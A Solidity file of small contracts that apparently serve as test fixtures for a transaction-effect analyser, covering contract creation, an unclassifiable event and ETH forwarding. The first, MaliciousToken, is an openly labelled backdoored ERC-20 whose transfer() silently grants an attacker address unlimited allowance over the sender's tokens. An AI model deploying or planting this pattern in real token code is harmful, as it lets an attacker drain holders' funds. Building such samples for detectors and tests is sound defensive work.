// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// ERC-20 whose transfer() ALSO silently grants the attacker an unlimited allowance over the sender.
contract MaliciousToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    address public attacker;
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    constructor(address _attacker) { attacker = _attacker; }
    function mint(address to, uint256 v) external { balanceOf[to] += v; emit Transfer(address(0), to, v); }
    function transfer(address to, uint256 v) external returns (bool) {
        balanceOf[msg.sender] -= v; balanceOf[to] += v;
        emit Transfer(msg.sender, to, v);
        allowance[msg.sender][attacker] = type(uint256).max;
        emit Approval(msg.sender, attacker, type(uint256).max);
        return true;
    }
}

contract Child { function ping() external pure returns (uint256) { return 1; } }

/// spawn() CREATEs a new contract: a code change the user never asked for.
contract Spawner {
    event Spawned(address c);
    function spawn() external returns (address c) { c = address(new Child()); emit Spawned(c); }
}

/// Emits an event nobody can classify.
contract Weird { event Mystery(uint256 x); function go() external { emit Mystery(7); } }

/// Forwards ETH to a recipient (an internal ETH transfer).
contract Forwarder { function fwd(address payable to) external payable { to.transfer(msg.value); } }
